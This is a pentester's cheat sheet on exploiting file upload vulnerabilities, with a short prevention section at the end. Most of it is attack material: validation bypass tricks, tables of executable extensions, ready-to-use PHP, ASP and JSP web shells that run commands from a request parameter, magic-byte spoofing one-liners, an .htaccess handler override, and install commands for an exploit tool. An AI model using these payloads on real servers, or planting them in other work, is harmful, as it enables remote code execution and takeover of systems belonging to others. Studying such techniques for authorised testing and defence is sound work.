### What is It:
A server-side vulnerability that abuses file upload functionalities by uploading malicious files to gain remote access to the backend web server and conduct post exploitation activity. While basic file validation functionalities can reduce risk these can be bypassed with clever strategies.
### How to Find It
The easiest way to find file upload vulnerabilities is to upload test files with certain file extensions, content types, and MIME types to see which successfully reach the server and which are denied. When testing file upload functionality you typically want to identify the web framework to understand the specific backend programming language the application is using. We'll tailor our file tests to the backend programming language to achieve remote code execution. 
### How to Exploit it:
Once you identify a valid file extension and MIME type you can upload a normal or obfuscated web shell to gain remote code execution access on the backend web server. 

NOTE: Many modern web applications implement client and server side file validation checks, so understanding common bypass techniques is critical for properly testing file upload functionality. 

#### Bypass Techniques:
1. Change filename and extension type upon uploading (capture request before forwarding to backend)
2. Fuzz allowed file extensions using ffuf and a wordlist to enumerate whitelists or blacklists
3. Try adding a double or reverse double file extension (e.g. ex1.ex2 or ex2.ex1)
4. Inject random special characters (URL-encoded or not) at the end of filenames before file extensions
5. Change the HTTP `Content-Type` Header and MIME Type (e.g. injecting `GIF8` at the start of a web shell file to spoof a GIF image)
6. XSS in file contents or comments
7. XXE in file contents
8. Inserting command injections in the filenames

#### Alternate Extensions
When the obvious `.php` is blocked, the server often still executes a less common extension.

| Language | Extensions                                                        |
| -------- | ----------------------------------------------------------------- |
| PHP      | `.php .php2 .php3 .php4 .php5 .php7 .pht .phtml .phar .phps .inc` |
| ASP      | `.asp .aspx .cer .asa .config`                                   |
| JSP      | `.jsp .jspx .jsw .jsv .jspf`                                     |

| Trick                       | Example                 | Description                                                        |
| --------------------------- | ----------------------- | ------------------------------------------------------------------ |
| Double extension            | `shell.jpg.php`         | Server validates the first extension, executes the last           |
| Reverse double extension    | `shell.php.jpg`         | Abuses Apache `AddHandler`/`AddType` misconfigurations             |
| Null byte (PHP < 5.3.4)     | `shell.php%00.jpg`      | Terminator drops the trailing allowed extension                    |
| Trailing characters         | `shell.php%20` `shell.php/` `shell.php.` | Stripped after the extension check                |

#### Web Shell Payloads
Minimal shells to place in the uploaded file. Prefer `shell_exec`/`passthru` if `system` is disabled.

```php
// PHP
<?php system($_GET['cmd']); ?>
<?php echo shell_exec($_GET['cmd']); ?>
<?php passthru($_REQUEST['cmd']); ?>
```
```asp
<% eval request("cmd") %>
```
```jsp
<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>
```

#### Magic Byte / Content Spoofing
When the server checks file content rather than just extension, prepend a real file signature so it passes as an image while the backend still executes the code. Pair with a `Content-Type: image/*` header and an executable extension.

| Type | Signature to prepend      | One-liner                                                            |
| ---- | ------------------------- | -------------------------------------------------------------------- |
| GIF  | `GIF8` / `GIF89a;`        | `echo 'GIF89a;<?php system($_GET["cmd"]); ?>' > shell.php`           |
| JPEG | `\xFF\xD8\xFF\xE0`        | `exiftool -Comment='<?php system($_GET["cmd"]); ?>' img.jpg`         |
| PNG  | `\x89PNG`                 | embed PHP in a PNG `tEXt`/`PLTE` chunk, then rename to executable ext |

If `.htaccess` upload is allowed, upload one that maps an image extension to PHP, then upload the shell as that extension:
```
AddType application/x-httpd-php .jpg
```

#### Gopherus
```Bash
#1
pipx install git+https://github.com/Esonhugh/Gopherus3.git
#2
gopherus --exploit PLATFORM
```

### How to Prevent It:
There are many ways application engineers can properly secure file upload functionality to prevent malicious software or executables from being uploaded:
1. Extension Validation - validate uploaded file types based on extensions by combining a whitelist and blacklist 
2. Content Validation - validate both the extension, content, and MIME type simultaneously to prevent spoofing of one or any of the headers (never trust client-side or client controlled data inherently)
3. Upload Disclosure - users should be blocked from seeing or directly accessing the uploads directory on the web server directly, as this can lead to payload execution. Files should be from the uploads directory to a download function on the server side before the client can see the uploads directory 
4. Disable commonly abused functions within backend programming languages that are used to execute system commands (e.g. `exec()`, `shell_exec`, `system()`, and `passthru()`)
5. Limit files sizes to prevent memory corruption abuses
6. Update supply chain libraries as soon as possible
7. Scan uploaded files for known signatures of malware and spoofing techniques
8. Utilize a WAF to block downstream payload execution if XSS or XXE payloads slip through file upload defenses